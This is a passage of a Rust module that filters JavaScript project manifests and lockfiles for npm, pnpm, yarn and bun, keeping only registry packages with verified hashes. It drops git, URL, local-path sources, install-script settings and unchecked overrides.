//! `package.json`, its workspace's members, and the lockfiles of npm, pnpm, yarn and bun.
//!
//! A dependency is kept when its name is an npm package's and its spec a version range, a
//! dist-tag, or `npm:<name>@<range>`: what the registry resolves. Kept between a workspace's
//! members, `workspace:`; and `catalog:` when the workspace's catalog has the package, its
//! range kept by the same rule. Git, URLs, paths and links are dropped. So are overrides that
//! would send a dependency anywhere else, and everything in the manifest that isn't a
//! dependency: scripts, config, bin, publishConfig, bun's trustedDependencies.

use std::collections::{BTreeMap, HashSet};
use std::path::Path;

use serde::Deserialize;
use serde::de::IgnoredAny;
use serde_json::{Map, Value, json};

use super::yaml::{self, Entries};
use super::{Dropped, Lock, Origins, Rebuilt, blank, members, read_file};
use crate::fetch::Installer;

/// JSR's packages as npm's, from its npm-compatible registry (npm.jsr.io)
const JSR_SCOPE: &str = "@jsr/";

/// The fields of a manifest that list dependencies, each kept entry by entry.
const DEPENDENCIES: [&str; 4] = [
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
];

/// The lockfiles, each the package manager that installs a project that has it, in the order
/// they are looked for.
const LOCKFILES: [(&str, Installer); 5] = [
    ("pnpm-lock.yaml", Installer::Pnpm),
    ("package-lock.json", Installer::Npm),
    ("yarn.lock", Installer::Yarn),
    ("bun.lock", Installer::Bun),
    ("bun.lockb", Installer::Bun),
];

/// What a spec may name besides the registry: the workspace's members and its catalogs.
#[derive(Default)]
struct Workspace {
    /// the members' package names
    members: HashSet<String>,
    /// the default catalog's packages, and each named catalog's, as filtered
    catalog: Map<String, Value>,
    catalogs: Map<String, Value>,
}

/// Whether `name` is an npm package's name: lower case letters, digits and `-._~`, not
/// starting with `.` or `_`, perhaps in a scope (`@scope/name`). Old packages may have upper
/// case letters.
pub(super) fn valid_name(name: &str) -> bool {
    let part = |p: &str| {
        !p.is_empty()
            && !p.starts_with(['.', '_'])
            && p.bytes()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'-' | b'.' | b'_' | b'~'))
    };
    if name.len() > 214 {
        return false;
    }
    match name.strip_prefix('@') {
        Some(scoped) => scoped
            .split_once('/')
            .is_some_and(|(scope, name)| part(scope) && part(name)),
        None => part(name),
    }
}

/// Whether `spec` is a version range or a dist-tag: what the registry resolves by itself.
pub(super) fn valid_range(spec: &str) -> bool {
    let spec = spec.trim();
    spec.len() <= 256
        && !spec.starts_with('.')
        && spec.bytes().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(
                    c,
                    b'.' | b'-' | b'+' | b'^' | b'~' | b'<' | b'>' | b'=' | b'*' | b'|' | b' '
                )
        })
}

/// `name@range` split, the name perhaps scoped; a name alone has no range.
pub(super) fn split_at_version(spec: &str) -> (&str, Option<&str>) {
    // a scope's `@` is the first character; the version's comes after the name
    match spec.char_indices().skip(1).find(|&(_, c)| c == '@') {
        Some((at, _)) => (&spec[..at], Some(&spec[at + 1..])),
        None => (spec, None),
    }
}

/// Why a dependency `name: spec` isn't one to keep, or none when it is.
fn why_not(name: &str, spec: &str, workspace: &Workspace) -> Option<&'static str> {
    if !valid_name(name) {
        return Some("not an npm package's name");
    }
    let spec = spec.trim();
    if let Some(alias) = spec.strip_prefix("npm:") {
        let (target, range) = split_at_version(alias);
        return (!valid_name(target) || !range.is_none_or(valid_range))
            .then_some("an alias to what isn't a package on the registry");
    }
    if let Some(range) = spec.strip_prefix("workspace:") {
        let fine = workspace.members.contains(name)
            && (matches!(range, "*" | "^" | "~") || valid_range(range));
        return (!fine).then_some("a workspace link to what isn't one of the workspace's members");
    }
    if let Some(catalog) = spec.strip_prefix("catalog:") {
        let entries = match catalog {
            "" | "default" => Some(&workspace.catalog),
            named => workspace.catalogs.get(named).and_then(Value::as_object),
        };
        return (!entries.is_some_and(|e| e.contains_key(name)))
            .then_some("a catalog entry the workspace doesn't have, or that was dropped");
    }
    let kind = |prefixes: &[&str]| prefixes.iter().any(|p| spec.starts_with(p));
    if kind(&["git+", "git:", "github:", "gitlab:", "bitbucket:", "gist:"]) {
        return Some("a git repository");
    }
    if kind(&["http:", "https:"]) {
        return Some("a tarball from a URL");
    }
    if kind(&["file:", "link:", "portal:", "exec:", "patch:"]) || spec.starts_with('.') {
        return Some("a local path or a link");
    }
    if spec.contains('/') {
        return Some("a GitHub repository");
    }
    (!valid_range(spec)).then_some("not a version range")
}

/// A dependency map's entries that pass, and those that don't.
fn filter_map(
    field: &str,
    map: &Value,
    workspace: &Workspace,
) -> (Map<String, Value>, Vec<Dropped>) {
    let mut kept = Map::new();
    let mut dropped = Vec::new();
    for (name, spec) in map.as_object().into_iter().flatten() {
        let Some(text) = spec.as_str() else {
            dropped.push(Dropped::new(
                format!("{field} {name}"),
                "not a version range",
            ));
            continue;
        };
        match why_not(name, text, workspace) {
            None => {
                kept.insert(name.clone(), json!(text.trim()));
            }
            Some(why) => dropped.push(Dropped::new(format!("{name}: {text}"), why)),
        }
    }
    (kept, dropped)
}

/// Overrides, of any package manager's: a selector (a name, `name@range`, `a>b`, `**/a`) to a
/// spec, or to more of them. Kept where the spec is one the registry resolves, a reference
/// to the manifest's own (`$name`), or pnpm's `-` (left out).
fn filter_overrides(field: &str, value: &Value) -> (Map<String, Value>, Vec<Dropped>) {
    let mut kept = Map::new();
    let mut dropped = Vec::new();
    let selector = |key: &str| {
        !key.is_empty()
            && key.len() <= 256
            && key.bytes().all(|c| {
                c.is_ascii_alphanumeric()
                    || matches!(
                        c,
                        b'@' | b'/'
                            | b'>'
                            | b'.'
                            | b'-'
                            | b'_'
                            | b'~'
                            | b'^'
                            | b'*'
                            | b'<'
                            | b'='
                            | b'|'
                            | b' '
                    )
            })
    };
    for (key, spec) in value.as_object().into_iter().flatten() {
        if !selector(key) {
            dropped.push(Dropped::new(
                format!("{field} {key}"),
                "not a package to override",
            ));
            continue;
        }
        match spec {
            Value::Object(_) => {
                let (inner, more) = filter_overrides(field, spec);
                dropped.extend(more);
                kept.insert(key.clone(), Value::Object(inner));
            }
            Value::String(text) => {
                let target = key.rsplit(['>', '/']).next().unwrap_or(key);
                let (target, _) = split_at_version(target);
                let target = if target.is_empty() || target == "." {
                    "x"
                } else {
                    target
                };
                let reference = text.strip_prefix('$').is_some_and(valid_name);
                let fine = reference
                    || text == "-"
                    || why_not(target, text, &Workspace::default()).is_none();
                if fine {
                    kept.insert(key.clone(), json!(text));
                } else {
                    dropped.push(Dropped::new(
                        format!("{field} {key}: {text}"),
                        "an override to what isn't a package on the registry",
                    ));
                }
            }
            _ => dropped.push(Dropped::new(
                format!("{field} {key}"),
                "not a version range",
            )),
        }
    }
    (kept, dropped)
}

/// A catalog's entries, filtered as dependencies are.
fn filter_catalog(field: &str, catalog: &Value) -> (Map<String, Value>, Vec<Dropped>) {
    filter_map(field, catalog, &Workspace::default())
}

/// A manifest rebuilt from what passes: its name and version, `private`, the dependencies kept
/// and its overrides. Answers it, what was dropped, and what it asks for.
fn rebuild(manifest: &Value, workspace: &Workspace) -> (Map<String, Value>, Vec<Dropped>) {
    let mut out = Map::new();
    let mut dropped = Vec::new();
    let name = manifest["name"].as_str().filter(|n| valid_name(n));
    out.insert("name".into(), json!(name.unwrap_or("project")));
    if let Some(version) = manifest["version"]
        .as_str()
        .filter(|v| valid_range(v) && v.starts_with(|c: char| c.is_ascii_digit()))
    {
        out.insert("version".into(), json!(version));
    }
    out.insert("private".into(), json!(true));
    for field in DEPENDENCIES {
        if manifest.get(field).is_some() {
            let (kept, more) = filter_map(field, &manifest[field], workspace);
            dropped.extend(more);
            if !kept.is_empty() {
                out.insert(field.into(), Value::Object(kept));
            }
        }
    }
    // which peers are optional: names alone, and whether
    if let Some(meta) = manifest["peerDependenciesMeta"].as_object() {
        let kept: Map<String, Value> = meta
            .iter()
            .filter(|(name, _)| valid_name(name))
            .map(|(name, m)| (name.clone(), json!({"optional": m["optional"] == true})))
            .collect();
        if !kept.is_empty() {
            out.insert("peerDependenciesMeta".into(), Value::Object(kept));
        }
    }
    for (field, value) in [
        ("overrides", &manifest["overrides"]),
        ("resolutions", &manifest["resolutions"]),
    ] {
        if value.is_object() {
            let (kept, more) = filter_overrides(field, value);
            dropped.extend(more);
            out.insert(field.into(), Value::Object(kept));
        }
    }
    if manifest["pnpm"]["overrides"].is_object() {
        let (kept, more) = filter_overrides("pnpm.overrides", &manifest["pnpm"]["overrides"]);
        dropped.extend(more);
        out.insert("pnpm".into(), json!({"overrides": kept}));
    }
    if manifest["pnpm"]["patchedDependencies"].is_object()
        || manifest["patchedDependencies"].is_object()
    {
        dropped.push(Dropped::new(
            "patchedDependencies",
            "patches are files of the project's, which the install isn't given",
        ));
    }
    if manifest.get("trustedDependencies").is_some() {
        dropped.push(Dropped::new(
            "trustedDependencies",
            "no package's install scripts run",
        ));
    }
    (out, dropped)
}

/// A manifest alone, without a workspace, rebuilt: one beside a deno.json.
pub(super) fn rebuild_alone(manifest: &Value) -> (Map<String, Value>, Vec<Dropped>) {
    rebuild(manifest, &Workspace::default())
}

/// The package manager a `packageManager` field names, if it is one corepack runs from the
/// registry by version: `pnpm@<version>` or `yarn@<version>` (yarn 2 or later), with an
/// optional hash. Corepack takes URLs there too: never.
fn package_manager(field: &str) -> Result<Installer, &'static str> {
    let (name, rest) = field
        .split_once('@')
        .ok_or("not a package manager and version")?;
    let (version, hash) = match rest.split_once('+') {
        Some((version, hash)) => (version, Some(hash)),
        None => (rest, None),
    };
    let numbers: Vec<&str> = version.split(['.', '-']).take(3).collect();
    let semver = numbers.len() == 3
        && numbers
            .iter()
            .all(|n| !n.is_empty() && n.bytes().all(|c| c.is_ascii_digit()))
        && version
            .bytes()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'.' | b'-'));
    let hash_fine = hash.is_none_or(|h| {
        h.split_once('.').is_some_and(|(kind, hex)| {
            matches!(kind, "sha1" | "sha224" | "sha256" | "sha384" | "sha512")
                && !hex.is_empty()
                && hex.bytes().all(|c| c.is_ascii_hexdigit())
        })
    });
    if !semver || !hash_fine {
        return Err("not a package manager by version: corepack would download it from anywhere");
    }
    match name {
        "pnpm" => Ok(Installer::Pnpm),
        "yarn" if numbers[0] != "1" => Ok(Installer::Yarn),
        "yarn" => Err("yarn 1, whose install scripts can't be turned off as yarn 4's are"),
        "npm" => Ok(Installer::Npm),
        _ => Err("not a package manager corepack runs"),
    }
}

/// The patterns a manifest's `workspaces` gives: a list, or one under `packages`.
fn workspace_patterns(manifest: &Value) -> Vec<String> {
    let list = match &manifest["workspaces"] {
        Value::Array(list) => list.clone(),
        Value::Object(o) => o
            .get("packages")
            .and_then(Value::as_array)
            .cloned()
            .unwrap_or_default(),
        _ => Vec::new(),
    };
    list.iter()
        .filter_map(Value::as_str)
        .map(str::to_owned)
        .collect()
}

/// pnpm-workspace.yaml, as much of it as is read: its members' folders, and its catalogs and
/// overrides.
#[derive(Deserialize)]
struct PnpmWorkspace {
    // each an Option, as `packages:` with nothing after it is null
    packages: Option<Vec<String>>,
    catalog: Option<Entries<String>>,
    catalogs: Option<Entries<Entries<String>>>,
    overrides: Option<Entries<String>>,
}

impl PnpmWorkspace {
    /// Its catalogs and overrides as JSON, to be filtered as package.json's are.
    fn to_json(&self) -> Value {
        let object = |entries: &Entries<String>| {
            Value::Object(
                entries
                    .0
                    .iter()
                    .map(|(name, spec)| (name.clone(), json!(spec)))
                    .collect(),
            )
        };
        let mut json = Map::new();
        if let Some(catalog) = &self.catalog {
            json.insert("catalog".into(), object(catalog));
        }
        if let Some(catalogs) = &self.catalogs {
            let catalogs = catalogs
                .0
                .iter()
                .map(|(name, catalog)| (name.clone(), object(catalog)));
            json.insert("catalogs".into(), Value::Object(catalogs.collect()));
        }
        if let Some(overrides) = &self.overrides {
            json.insert("overrides".into(), object(overrides));
        }
        Value::Object(json)
    }
}

/// A workspace as found: pnpm-workspace.yaml as JSON, the members' folders and manifests, and
/// what their links may name.
struct Found {
    pnpm_workspace: Value,
    member_dirs: Vec<String>,
    manifests: Vec<(String, Value)>,
    workspace: Workspace,
}

/// The workspace of the project in `project`, its root manifest `root`.
fn find_workspace(
    project: &Path,
    root: &Value,
    dropped: &mut Vec<Dropped>,
) -> Result<Found, String> {
    let pnpm_workspace = match read_file(&project.join("pnpm-workspace.yaml"))? {
        None => None,
        Some(text) => match yaml::read::<PnpmWorkspace>(&text) {
            Ok(workspace) => Some(workspace),
            Err(why) => {
                dropped.push(Dropped::new(
                    "pnpm-workspace.yaml",
                    format!("it couldn't be read: {why}"),
                ));
                None
            }
        },
    };
    let mut patterns = workspace_patterns(root);
    if let Some(pnpm) = &pnpm_workspace {
        patterns.extend(pnpm.packages.iter().flatten().cloned());
    }
    let (member_dirs, more) = members(project, &patterns, "package.json");
    dropped.extend(more);
    let mut manifests: Vec<(String, Value)> = Vec::new();
    for dir in &member_dirs {
        let path = project.join(dir).join("package.json");
        match read_file(&path)?.map(|t| serde_json::from_str::<Value>(&t)) {
            Some(Ok(manifest)) => manifests.push((dir.clone(), manifest)),
            _ => dropped.push(Dropped::new(format!("{dir}/package.json"), "it isn't JSON")),
        }
    }

    // the workspace: its members' names, and its catalogs, pnpm's and bun's
    let mut workspace = Workspace {
        members: manifests
            .iter()
            .filter_map(|(_, m)| m["name"].as_str().map(str::to_owned))
            .collect(),
        ..Workspace::default()
    };
    let pnpm_workspace = pnpm_workspace
        .as_ref()
        .map_or(Value::Null, PnpmWorkspace::to_json);
    for source in [&pnpm_workspace, root, &root["workspaces"]] {
        if source["catalog"].is_object() {
            let (kept, more) = filter_catalog("catalog", &source["catalog"]);
            dropped.extend(more);
            workspace.catalog.extend(kept);
        }
        for (name, catalog) in source["catalogs"].as_object().into_iter().flatten() {
            let (kept, more) = filter_catalog(&format!("catalog {name}"), catalog);
            dropped.extend(more);
            workspace.catalogs.insert(name.clone(), Value::Object(kept));
        }
    }
    Ok(Found {
        pnpm_workspace,
        member_dirs,
        manifests,
        workspace,
    })
}

/// The package manager that installs the project in `project`: the one whose lockfile it has,
/// or that its `packageManager` names, else pnpm; and the lockfiles found besides. Never the
/// version it names: the fetch image's own pnpm and yarn install, as the version is code the
/// project would choose.
fn choose_installer(
    project: &Path,
    root: &Value,
    dropped: &mut Vec<Dropped>,
) -> (Installer, Vec<(&'static str, Installer)>) {
    let named = root["packageManager"]
        .as_str()
        .map(|field| (field, package_manager(field)));
    let lockfiles: Vec<(&str, Installer)> = LOCKFILES
        .into_iter()
        .filter(|(name, _)| project.join(name).is_file())
        .collect();
    let installer = match (&named, lockfiles.first()) {
        (Some((_, Ok(installer))), _)
            if lockfiles.is_empty() || lockfiles.iter().any(|(_, i)| i == installer) =>
        {
            *installer
        }
        (_, Some((_, installer))) => *installer,
        _ => Installer::Pnpm,
    };
    match named {
        Some((_, Ok(manager))) if manager == installer => {}
        Some((_, Ok(Installer::Npm))) | None => {}
        Some((field, Ok(_))) => dropped.push(Dropped::new(
            format!("packageManager {field}"),
            format!("{} installs it, by its lockfile", installer.as_str()),
        )),
        Some((field, Err(why))) => {
            dropped.push(Dropped::new(format!("packageManager {field}"), why));
        }
    }
    (installer, lockfiles)
}

/// The lockfile `name` of the project in `project`, kept as it is when it checks out: then
/// among the `files` too.
fn keep_lockfile(
    project: &Path,
    name: &str,
    dependency_dropped: bool,
    origins: &Origins,
    member_dirs: &[String],
    files: &mut Vec<(String, String)>,
) -> Result<Lock, String> {
    let checked = if name == "bun.lockb" {
        Err("bun's binary lockfile can't be checked".to_owned())
    } else if dependency_dropped {
        Err("it pins dependencies the filter dropped".to_owned())
    } else {
        let text = read_file(&project.join(name))?.unwrap_or_default();
        if blank(&text) {
            // as if there were none: one with nothing in it pins nothing
            return Ok(Lock::None);
        }
        check_lockfile(name, &text, origins, member_dirs).map(|()| text)
    };
    Ok(match checked {
        Ok(text) => {
            files.push((name.to_owned(), text));
            Lock::Kept(name.to_owned())
        }
        Err(why) => Lock::Dropped {
            name: name.to_owned(),
            why,
        },
    })
}

/// The project in `project`, with its workspace and lockfile, rebuilt.
pub(super) fn read(project: &Path, origins: &Origins) -> Result<Rebuilt, String> {
    let text = read_file(&project.join("package.json"))?.ok_or("There is no package.json.")?;
    let root: Value =
        serde_json::from_str(&text).map_err(|e| format!("package.json isn't JSON: {e}"))?;
    let mut dropped = Vec::new();
    let Found {
        pnpm_workspace,
        member_dirs,
        manifests,
        workspace,
    } = find_workspace(project, &root, &mut dropped)?;

    let (mut rebuilt_root, more) = rebuild(&root, &workspace);
    // the root's dependencies are what was asked for
    let asked: Vec<(String, String)> = DEPENDENCIES[..3]
        .iter()
        .flat_map(|field| rebuilt_root.get(*field).and_then(Value::as_object))
        .flatten()
        .map(|(name, spec)| (name.clone(), spec.as_str().unwrap_or_default().to_owned()))
        .collect();
    let mut dependency_dropped = !more.is_empty();
    dropped.extend(more);
    let mut files = Vec::new();
    for (dir, manifest) in &manifests {
        let (rebuilt, more) = rebuild(manifest, &workspace);
        dependency_dropped |= !more.is_empty();
        dropped.extend(more.into_iter().map(|d| Dropped {
            what: format!("{dir}: {}", d.what),
            ..d
        }));
        files.push((
            format!("{dir}/package.json"),
            serde_json::to_string_pretty(&rebuilt).expect("JSON"),
        ));
    }

    let (installer, lockfiles) = choose_installer(project, &root, &mut dropped);
    if !member_dirs.is_empty() && installer != Installer::Pnpm {
        let mut workspaces = json!(member_dirs);
        // bun's catalogs are beside its workspaces
        if installer == Installer::Bun
            && (!workspace.catalog.is_empty() || !workspace.catalogs.is_empty())
        {
            workspaces = json!({"packages": member_dirs, "catalog": workspace.catalog,
                                "catalogs": workspace.catalogs});
        }
        rebuilt_root.insert("workspaces".into(), workspaces);
    }
    let mut rebuilt = super::Rebuilt::new(installer);
    rebuilt.files.push((
        "package.json".into(),
        serde_json::to_string_pretty(&rebuilt_root).expect("JSON"),
    ));
    rebuilt.files.extend(files);

    // pnpm's workspace: its members, catalogs and overrides, filtered
    if installer == Installer::Pnpm {
        let mut overrides = Map::new();
        if pnpm_workspace["overrides"].is_object() {
            let (kept, more) = filter_overrides("overrides", &pnpm_workspace["overrides"]);
            dependency_dropped |= !more.is_empty();
            dropped.extend(more);
            overrides = kept;
        }
        if !member_dirs.is_empty()
            || !workspace.catalog.is_empty()
            || !workspace.catalogs.is_empty()
            || !overrides.is_empty()
        {
            rebuilt.files.push((
                "pnpm-workspace.yaml".into(),
                pnpm_workspace_yaml(&member_dirs, &workspace, &overrides),
            ));
        }
    }

    // the lockfile, as it is, when it checks out
    rebuilt.lock = match lockfiles.iter().find(|(_, i)| *i == installer) {
        None => Lock::None,
        Some((name, _)) => keep_lockfile(
            project,
            name,
            dependency_dropped,
            origins,
            &member_dirs,
            &mut rebuilt.files,
        )?,
    };
    rebuilt.dropped = dropped;
    rebuilt.asked = asked;
    rebuilt.members = member_dirs.len();
    Ok(rebuilt)
}

/// pnpm-workspace.yaml as rebuilt: its members, catalogs and overrides.
fn pnpm_workspace_yaml(
    members: &[String],
    workspace: &Workspace,
    overrides: &Map<String, Value>,
) -> String {
    let quote = |s: &str| format!("'{}'", s.replace('\'', "''"));
    let mut out = String::new();
    if !members.is_empty() {
        out.push_str("packages:\n");
        for member in members {
            out.push_str(&format!("  - {}\n", quote(member)));
        }
    }
    let map = |out: &mut String, indent: &str, entries: &Map<String, Value>| {
        for (name, spec) in entries {
            if let Some(spec) = spec.as_str() {
                out.push_str(&format!("{indent}{}: {}\n", quote(name), quote(spec)));
            }
        }
    };
    if !workspace.catalog.is_empty() {
        out.push_str("catalog:\n");
        map(&mut out, "  ", &workspace.catalog);
    }
    if !workspace.catalogs.is_empty() {
        out.push_str("catalogs:\n");
        for (name, entries) in &workspace.catalogs {
            out.push_str(&format!("  {}:\n", quote(name)));
            map(&mut out, "    ", entries.as_object().unwrap_or(&Map::new()));
        }
    }
    if !overrides.is_empty() {
        out.push_str("overrides:\n");
        map(&mut out, "  ", overrides);
    }
    out
}

/// Why a lockfile can't be kept, or nothing when it can: every package in it is on the
/// registry with its hash, or a member of the workspace.
pub(crate) fn check_lockfile(
    name: &str,
    text: &str,
    origins: &Origins,
    members: &[String],
) -> Result<(), String> {
    match name {
        "package-lock.json" => check_package_lock(text, origins, members),
        "pnpm-lock.yaml" => check_pnpm_lock(text, origins, members),
        "yarn.lock" => check_yarn_lock(text, origins, members),
        "bun.lock" => check_bun_lock(text, origins, members),
        _ => Err("it isn't a lockfile that can be checked".to_owned()),
    }
}

/// `path` with its `.` and `..` worked out, if it stays within the project.
fn normal_path(path: &Path) -> Option<String> {
    use std::path::Component;
    let mut parts: Vec<&str> = Vec::new();
    for part in path.components() {
        match part {
            Component::Normal(name) => parts.push(name.to_str()?),
            Component::CurDir => {}
            Component::ParentDir => {
                parts.pop()?;
            }
            Component::RootDir | Component::Prefix(_) => return None,
        }
    }
    Some(parts.join("/"))
}

fn is_member(members: &[String], path: &str) -> bool {
    let path = path.trim_start_matches("./").trim_end_matches('/');
    path.is_empty() || path == "." || members.iter().any(|m| m == path)
}

/// npm's: each package's tarball on the registry with its sha512, or a link to a member.
pub(crate) fn check_package_lock(
    text: &str,
    origins: &Origins,
    members: &[String],
) -> Result<(), String> {
    let lock: Value = serde_json::from_str(text).map_err(|_| "it isn't JSON".to_owned())?;
    if lock["lockfileVersion"].as_u64().is_none_or(|v| v < 2) {
        return Err("it is of npm 6 or older, which this can't check".to_owned());
    }
    let packages = lock["packages"].as_object().ok_or("it lists no packages")?;
    for (path, entry) in packages {
        if path.is_empty() {
            continue;
        }
        let installed = path.starts_with("node_modules/") || path.contains("/node_modules/");
        let fine = if !installed {
            // a workspace member's folder
            is_member(members, path)
        } else if entry["link"] == true {
            entry["resolved"]
                .as_str()
                .is_some_and(|r| is_member(members, r))
        } else {
            // one `inBundle` too: npm doesn't go by that flag alone. The package's own name, an
            // alias's included, says which registry it is from
            let name = entry["name"]
                .as_str()
                .unwrap_or_else(|| path.rsplit("node_modules/").next().unwrap_or_default());
            on_registry(entry["resolved"].as_str(), registry_of(name, origins))
                && entry["integrity"].as_str().is_some_and(sha512)
        };
        if !fine {
            return Err(format!(
                "{path} isn't a package on the registry with its hash"
            ));
        }
    }
    Ok(())
}

/// The registry package `name` comes from: JSR's npm-compatible one for the `@jsr/` scope,
/// npm's for every other.
fn registry_of<'a>(name: &str, origins: &'a Origins) -> &'a str {
    if name.starts_with(JSR_SCOPE) {
        &origins.jsr_npm
    } else {
        &origins.npm
    }
}

fn on_registry(url: Option<&str>, registry: &str) -> bool {
    url.is_some_and(|u| u.starts_with(registry) && !u.contains(".."))
}

fn sha512(integrity: &str) -> bool {
    integrity
        .split_whitespace()
        .any(|h| h.starts_with("sha512-") && h.len() > 20)
}

/// pnpm-lock.yaml, as much of it as is checked.
#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct PnpmLock {
    lockfile_version: Option<String>,
    patched_dependencies: Option<IgnoredAny>,
    pnpmfile_checksum: Option<IgnoredAny>,
    package_extensions_checksum: Option<IgnoredAny>,
    importers: Option<Entries<PnpmImporter>>,
    packages: Option<Entries<PnpmPackage>>,
    /// each package as installed, with what it depends on (pnpm 9 and on)
    snapshots: Option<Entries<PnpmSnapshot>>,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct PnpmImporter {
    dependencies: Option<Entries<PnpmDependency>>,
    dev_dependencies: Option<Entries<PnpmDependency>>,
    optional_dependencies: Option<Entries<PnpmDependency>>,
}

#[derive(Deserialize)]
struct PnpmDependency {
    /// what it resolved to: a version, or a link to a member
    version: String,
}

#[derive(Deserialize)]
struct PnpmPackage {
    /// how it was resolved: `integrity` alone for a package from the registry
    resolution: Option<Entries<String>>,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct PnpmSnapshot {
    /// pnpm 10 and 11 take one here when the package has none: never
    resolution: Option<IgnoredAny>,
    dependencies: Option<Entries<String>>,
    optional_dependencies: Option<Entries<String>>,
}

/// Whether `version` is what pnpm records of a package from the registry: `1.2.3`, with the
/// peers it was installed with (`1.2.3(react@18.2.0)`), or an alias's `name@1.2.3`. Not a URL
/// or a path.
fn pnpm_version(version: &str) -> bool {
    let (version, peers) = version
        .split_once('(')
        .map_or((version, ""), |(v, peers)| (v, peers));
    let exact = match split_at_version(version) {
        (name, Some(version)) => valid_name(name) && exact_version(version),
        (version, None) => exact_version(version),
    };
    exact && !peers.contains(':')
}

/// pnpm's: each package resolved by its integrity alone (one from elsewhere has a tarball, a
/// repository or a folder), each importer a member, and no patches or hooks.
pub(super) fn check_pnpm_lock(
    text: &str,
    origins: &Origins,
    members: &[String],
) -> Result<(), String> {
    let lock: PnpmLock = yaml::read(text).map_err(|why| format!("it couldn't be read: {why}"))?;
    if lock.lockfile_version.is_none() {
        return Err("it isn't a pnpm lockfile".to_owned());
    }
    for (key, recorded) in [
        ("patchedDependencies", &lock.patched_dependencies),
        ("pnpmfileChecksum", &lock.pnpmfile_checksum),
        (
            "packageExtensionsChecksum",
            &lock.package_extensions_checksum,
        ),
    ] {
        if recorded.is_some() {
            return Err(format!("it records {key}, which the install isn't given"));
        }
    }
    for (importer, entry) in lock.importers.iter().flat_map(|i| &i.0) {
        if !is_member(members, importer) {
            return Err(format!("{importer} isn't a member of the workspace"));
        }
        let dependencies = [
            &entry.dependencies,
            &entry.dev_dependencies,
            &entry.optional_dependencies,
        ];
        for (name, dependency) in dependencies.into_iter().flatten().flat_map(|d| &d.0) {
            let version = &dependency.version;
            // a member's link is relative to the importer's folder
            let link = version.strip_prefix("link:").is_some_and(|path| {
                let path = Path::new(importer).join(path);
                normal_path(&path).is_some_and(|p| is_member(members, &p))
            });
            if !link && !pnpm_version(version) {
                return Err(format!("{importer} has {name} at {version}"));
            }
        }
    }
    for (snapshot, entry) in lock.snapshots.iter().flat_map(|s| &s.0) {
        if entry.resolution.is_some() {
            return Err(format!(
                "{snapshot} is resolved where pnpm wouldn't check it"
            ));
        }
        let (_, version) = split_at_version(snapshot);
        let dependencies = [&entry.dependencies, &entry.optional_dependencies];
        let versions = dependencies.into_iter().flatten().flat_map(|d| &d.0);
        if !version.is_some_and(pnpm_version)
            || versions.clone().any(|(_, version)| !pnpm_version(version))
        {
            return Err(format!(
                "{snapshot} isn't a package on the registry with its hash"
            ));
        }
    }
    for (package, entry) in lock.packages.iter().flat_map(|p| &p.0) {
        if !split_at_version(package).1.is_some_and(pnpm_version) {
            return Err(format!(
                "{package} isn't a package on the registry with its hash"
            ));
        }
        // its hash, and for a JSR package the tarball where npm.jsr.io keeps it, which isn't
        // where npm's would be
        let resolution = entry.resolution.as_ref().map_or(&[][..], |r| &r.0[..]);
        let name = split_at_version(package).0;
        let fine = match resolution {
            [(key, hash)] => key == "integrity" && sha512(hash),
            [(first, a), (second, b)] => {
                let (hash, tarball) = match (first.as_str(), second.as_str()) {
                    ("integrity", "tarball") => (a, b),
                    ("tarball", "integrity") => (b, a),
                    _ => {
                        return Err(format!(
                            "{package} isn't a package on the registry with its hash"
                        ));
                    }
                };
                sha512(hash) && jsr_tarball(name, tarball, origins)
            }
            _ => false,
        };
        if !fine {
            return Err(format!(
                "{package} isn't a package on the registry with its hash"
            ));
        }
    }
    Ok(())
}

/// An entry of yarn.lock, as much of it as is checked: none of `__metadata`'s.
#[derive(Deserialize)]
struct YarnEntry {
    /// where it comes from, `name@npm:1.2.3` for the registry
    resolution: Option<String>,
    checksum: Option<IgnoredAny>,
}

/// Whether `version` is a version and nothing else: `1.2.3`, `1.0.0-rc.1+build`.
fn exact_version(version: &str) -> bool {
    version.starts_with(|c: char| c.is_ascii_digit())
        && version.len() <= 256
        && version.split(['-', '+']).next().is_some_and(|core| {
            core.split('.').count() == 3 && core.split('.').all(|n| !n.is_empty())
        })
        && version
            .bytes()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'.' | b'-' | b'+'))
}

/// Whether `locator` is yarn's for a version of a package on the registry, `name@npm:1.2.3`,
/// with no parameters after it (`::__archiveUrl=` would fetch it from elsewhere); but for a
/// JSR package, the one parameter `__archiveUrl` of its tarball on npm.jsr.io, where it is.
fn yarn_registry_locator(locator: &str, origins: &Origins) -> bool {
    let (locator, archive) = match locator.split_once("::") {
        Some((locator, params)) => match params.strip_prefix("__archiveUrl=") {
            Some(url) if !url.contains('&') => (locator, Some(url)),
            _ => return false,
        },
        None => (locator, None),
    };
    let name = split_at_version(locator).0;
    plain_registry_locator(locator)
        && archive.is_none_or(|url| {
            let url = percent_encoding::percent_decode_str(url).decode_utf8_lossy();
            jsr_tarball(name, &url, origins)
        })
}

/// Whether `locator` is `name@npm:1.2.3`, and nothing after it.
fn plain_registry_locator(locator: &str) -> bool {
    let (name, source) = split_at_version(locator);
    valid_name(name)
        && source
            .and_then(|s| s.strip_prefix("npm:"))
            .is_some_and(exact_version)
}

/// Whether `url` is the tarball of JSR package `name` (`@jsr/...`) on JSR's npm registry: no
/// other package's may be there, nor one of these elsewhere.
fn jsr_tarball(name: &str, url: &str, origins: &Origins) -> bool {
    name.starts_with(JSR_SCOPE) && on_registry(Some(url), &origins.jsr_npm)
}

/// Whether `locator` is one of the patches built into yarn (of typescript, fsevents or
/// resolve), on a version from the registry: `typescript@patch:typescript@npm%3A5.6.0
/// #optional!builtin<compat/typescript>::version=5.6.0&hash=abc`.
fn yarn_builtin_patch(locator: &str) -> bool {
    let (name, source) = split_at_version(locator);
    let Some(patch) = source.and_then(|s| s.strip_prefix("patch:")) else {
        return false;
    };
    let Some((patched, rest)) = patch.split_once('#') else {
        return false;
    };
    let (which, params) = rest.split_once("::").unwrap_or((rest, ""));
    let patched = percent_encoding::percent_decode_str(patched).decode_utf8_lossy();
    let builtin = ["typescript", "fsevents", "resolve"]
        .iter()
        .any(|&b| name == b && which == format!("optional!builtin<compat/{b}>"));
    let params_fine = params.is_empty()
